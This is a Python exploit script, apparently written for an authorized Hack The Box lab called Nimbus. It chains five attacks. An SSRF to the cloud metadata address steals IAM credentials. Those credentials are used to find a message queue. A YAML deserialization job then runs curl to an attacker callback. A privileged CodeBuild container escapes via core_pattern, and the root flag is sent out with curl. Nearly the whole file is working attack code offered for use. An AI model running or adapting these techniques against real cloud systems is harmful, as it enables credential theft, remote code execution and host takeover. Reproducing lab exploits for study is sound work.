#!/usr/bin/env python3
"""Nimbus, end to end reproduction.

Scope: authorized HTB lab instance only. Every value you need (target address,
callback address, queue URL) is supplied at run time. No credentials, tokens or
flags are embedded in this file.

Phases
  1  SSRF probe: encoded metadata address plus a .yaml query suffix
  2  Metadata credentials for the web role
  3  Queue discovery with those credentials
  4  Job injection: unsafe YAML deserialization in the worker
  5  Emulator control plane, privileged CodeBuild, core_pattern host escape

Requirements: python3, requests, boto3. Add the lab hostnames to /etc/hosts
(nimbus.htb and aws.nimbus.htb) before running phases 3 to 5.
"""

import argparse
import base64
import json
import sys
import textwrap

import requests

META = "2852039166"          # decimal form of the link-local metadata address
SUFFIX = "?x=.yaml"          # satisfies the extension check without changing the path


def phase1_ssrf(target: str, path: str) -> str:
    """Fetch an arbitrary path through the job preview and return the raw body."""
    url = f"http://{target}/jobs/preview"
    payload = {"url": f"http://{META}{path}{SUFFIX}"}
    r = requests.post(url, data=payload, timeout=45,
                      headers={"Host": "nimbus.htb"})
    r.raise_for_status()
    start = r.text.find("<h3>Raw response</h3><pre>")
    if start == -1:
        raise RuntimeError("preview did not return a raw response block")
    body = r.text[start:]
    body = body.split("<pre>", 1)[1].split("</pre>", 1)[0]
    return (body.replace("&quot;", '"').replace("&#34;", '"')
                .replace("&amp;", "&").replace("&lt;", "<").replace("&gt;", ">"))


def phase2_credentials(target: str) -> dict:
    roles = phase1_ssrf(target, "/latest/meta-data/iam/security-credentials/")
    role = roles.strip().splitlines()[0]
    print(f"[+] role: {role}")
    raw = phase1_ssrf(target, f"/latest/meta-data/iam/security-credentials/{role}")
    return json.loads(raw)


def boto(service: str, creds: dict | None = None, endpoint: str = "http://aws.nimbus.htb"):
    import boto3
    from botocore.config import Config
    kw = dict(endpoint_url=endpoint, region_name="us-east-1",
              config=Config(retries={"max_attempts": 2}, connect_timeout=10))
    if creds:
        kw.update(aws_access_key_id=creds["AccessKeyId"],
                  aws_secret_access_key=creds["SecretAccessKey"],
                  aws_session_token=creds["Token"])
    return boto3.client(service, **kw)


def phase3_queue(creds: dict) -> str:
    sqs = boto("sqs", creds)
    queues = sqs.list_queues().get("QueueUrls", [])
    print(f"[+] queues: {queues}")
    if not queues:
        raise RuntimeError("no queues visible to this role")
    return queues[0]


def phase4_inject(creds: dict, queue_url: str, callback: str) -> None:
    """Unsafe deserialization proof: callback rather than a shell."""
    sqs = boto("sqs", creds)
    body = textwrap.dedent(f"""
        name: probe
        schedule: '* * * * *'
        runtime: python3.11
        payload: !!python/object/apply:os.system ["curl -s {callback}/worker-hit"]
    """).strip()
    sqs.send_message(QueueUrl=queue_url, MessageBody=body)
    print("[+] job sent, watch the listener for /worker-hit")


def phase5_codebuild(callback: str, bucket: str) -> None:
    """Privileged build container, privilege-drop bypass, core_pattern escape.

    The build commands report through an object in the emulator bucket because
    the build log is not forwarded for successful builds.
    """
    script = textwrap.dedent(f"""
        set -u
        UP=$(sed -n 's/.*upperdir=\\([^,]*\\).*/\\1/p' /proc/mounts | head -1)
        printf '#!/bin/sh\\ncat /root/root.txt > %s/rootflag.txt 2>&1\\nchmod 777 %s/rootflag.txt\\n' "$UP" "$UP" > /exploit.sh
        chmod +x /exploit.sh
        echo "|$UP/exploit.sh" > /proc/sys/kernel/core_pattern
        ulimit -c unlimited
        bash -c 'kill -SEGV $$' 2>/dev/null
        sleep 4
        cat /rootflag.txt > /tmp/out.txt 2>&1
        curl -s -X PUT --data-binary @/tmp/out.txt "http://172.18.0.2:4566/{bucket}/rootflag.txt"
    """).strip()
    b64 = base64.b64encode(script.encode()).decode()

    buildspec = (
        "version: 0.2\nphases:\n  build:\n    commands:\n"
        f"      - echo {b64} | base64 -d > /tmp/e.sh\n"
        "      - bash /tmp/e.sh\n"
    )
    # non-zero uid makes the entrypoint skip its gosu drop, so the build stays root
    idfunc = [{"name": "BASH_FUNC_id%%", "value": "() { echo uid=1000; }",
               "type": "PLAINTEXT"}]

    cb = boto("codebuild")
    project = "nimbus-poc"
    try:
        cb.delete_project(name=project)
    except Exception:
        pass
    cb.create_project(
        name=project,
        source={"type": "NO_SOURCE", "buildspec": buildspec},
        artifacts={"type": "NO_ARTIFACTS"},
        environment={"type": "LINUX_CONTAINER", "image": "floci/floci:latest",
                     "computeType": "BUILD_GENERAL1_SMALL", "privilegedMode": True,
                     "environmentVariables": idfunc},
        serviceRole="arn:aws:iam::000000000000:role/placeholder",
    )
    build = cb.start_build(projectName=project, environmentVariablesOverride=idfunc)["build"]
    print(f"[+] build {build['id']} started; then read {bucket}/rootflag.txt")


def main() -> None:
    ap = argparse.ArgumentParser(description="Nimbus reproduction, authorized lab only")
    ap.add_argument("--target", required=True, help="assigned lab address")
    ap.add_argument("--callback", required=True, help="your listener, for example http://10.10.16.14:8002")
    ap.add_argument("--bucket", default="nimbus-dev-artifacts")
    ap.add_argument("--phase", type=int, default=1, choices=range(1, 6))
    ap.add_argument("--creds", help="credentials JSON from phase 2, skips the fetch")
    args = ap.parse_args()

    if args.phase <= 2:
        creds = phase2_credentials(args.target)
        print(json.dumps({k: (v[:4] + "..." if isinstance(v, str) and k != "Type" else v)
                          for k, v in creds.items()}, indent=2))
        return

    creds = json.loads(args.creds) if args.creds else phase2_credentials(args.target)
    queue = phase3_queue(creds)
    if args.phase == 3:
        return
    phase4_inject(creds, queue, args.callback)
    if args.phase == 4:
        return
    phase5_codebuild(args.callback, args.bucket)


if __name__ == "__main__":
    try:
        main()
    except requests.RequestException as exc:
        sys.exit(f"request failed: {exc}")